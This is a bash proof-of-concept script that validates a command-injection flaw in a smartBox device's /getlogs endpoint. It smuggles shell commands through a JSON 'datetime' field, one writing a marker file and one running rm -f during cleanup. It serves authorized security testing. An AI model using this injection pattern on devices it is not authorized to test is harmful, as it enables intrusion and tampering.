#!/bin/bash
# Benign validation of the /getlogs command-injection finding.
#
# This script writes one marker file in the device's volatile /tmp/boxupdate
# directory, downloads it, and removes it. It does not provide a general
# command-execution interface and does not change firmware or settings.
#
# Usage:
#   SBX_OUT=/path/to/output scripts/getlogs_validate.sh --execute
#   SBX_SSID=smartBox-32B0 SBX_PSK=... SBX_OUT=... scripts/getlogs_validate.sh --execute --connect
#
# The device must be one you own or are authorized to test, on an isolated
# network. Read scripts/README.md first.
set -u

HOST="${SBX_HOST:-192.168.5.1}"
OUT="${SBX_OUT:-}"
EXECUTE=0
CONNECT=0
SSID="${SBX_SSID:-}"
PSK="${SBX_PSK:-}"

while [ $# -gt 0 ]; do
  case "$1" in
    --execute) EXECUTE=1; shift ;;
    --connect) CONNECT=1; shift ;;
    --host) HOST="${2:?host required}"; shift 2 ;;
    --out) OUT="${2:?output directory required}"; shift 2 ;;
    --ssid) SSID="${2:?SSID required}"; shift 2 ;;
    --psk) PSK="${2:?PSK required}"; shift 2 ;;
    -h|--help) sed -n '1,24p' "$0"; exit 0 ;;
    *) echo "unknown argument: $1" >&2; exit 2 ;;
  esac
done

if [ "$EXECUTE" -ne 1 ]; then
  echo "DRY RUN. Re-run with --execute after reading scripts/README.md."
  echo "host=$HOST out=${OUT:-<unset>} connect=$CONNECT"
  exit 0
fi

if [ -z "$OUT" ]; then
  echo "SBX_OUT is required (or use --out)." >&2
  exit 2
fi
mkdir -p "$OUT"

ORIG_UUID=""
cleanup() {
  # Remove the marker and the log archive created by the benign request.
  python3 - "$HOST" "20260101000001\$(rm -f /tmp/boxupdate/sbx_validate_* /tmp/boxupdate/applogs-20260101000000*)" > "$OUT/cleanup.json" <<'PY'
import json
import sys

host, command = sys.argv[1], sys.argv[2]
print(json.dumps({
    "datetime": command,
    "carbrand": "",
    "carmodel": "",
    "carmakeyear": "",
    "carproblem": "",
}))
PY
  curl -sS -m 20 -o /dev/null -X POST -H 'Content-Type: application/json' \
    --data-binary @"$OUT/cleanup.json" "http://$HOST/getlogs" >/dev/null 2>&1 || true

  if [ "$CONNECT" -eq 1 ] && [ -n "$ORIG_UUID" ]; then
    nmcli --wait 30 con up uuid "$ORIG_UUID" >/dev/null 2>&1 || true
  fi
}
trap cleanup EXIT INT TERM

if [ "$CONNECT" -eq 1 ]; then
  if [ -z "$SSID" ] || [ -z "$PSK" ]; then
    echo "--connect requires SBX_SSID and SBX_PSK" >&2
    exit 2
  fi
  ORIG_UUID="$(nmcli -t -f UUID,DEVICE con show --active 2>/dev/null | awk -F: '$2=="wlan0"{print $1; exit}')"
  echo "connecting wlan0 to $SSID" | tee "$OUT/run.txt"
  nmcli --wait 40 dev wifi connect "$SSID" password "$PSK" >>"$OUT/run.txt" 2>&1 || {
    echo "connection failed; see $OUT/run.txt" >&2
    exit 1
  }
fi

MARKER="sbx_validate_$(date +%s)"
PAYLOAD="$OUT/payload.json"
python3 - "$MARKER" > "$PAYLOAD" <<'PY'
import json
import sys

marker = sys.argv[1]
print(json.dumps({
    "datetime": f"20260101000000$(echo {marker} >/tmp/boxupdate/{marker})",
    "carbrand": "",
    "carmodel": "",
    "carmakeyear": "",
    "carproblem": "",
}))
PY

{
  echo "date=$(date -Is)"
  echo "host=$HOST"
  echo "marker=$MARKER"
  echo "--- reachability ---"
  curl -sS -m 5 -o /dev/null -w 'getboxinfos http=%{http_code}\n' "http://$HOST/getboxinfos" || true
  echo "--- POST /getlogs ---"
  curl -sS -m 20 -i -X POST -H 'Content-Type: application/json' \
    --data-binary @"$PAYLOAD" "http://$HOST/getlogs" 2>&1 | head -60
  sleep 1
  echo "--- fetch marker ---"
  curl -sS -m 8 -o "$OUT/marker.txt" -w 'marker_http=%{http_code}\n' "http://$HOST/$MARKER" || true
  echo "--- marker body ---"
  cat "$OUT/marker.txt" 2>/dev/null || true
} | tee -a "$OUT/run.txt"

echo "done; output in $OUT"
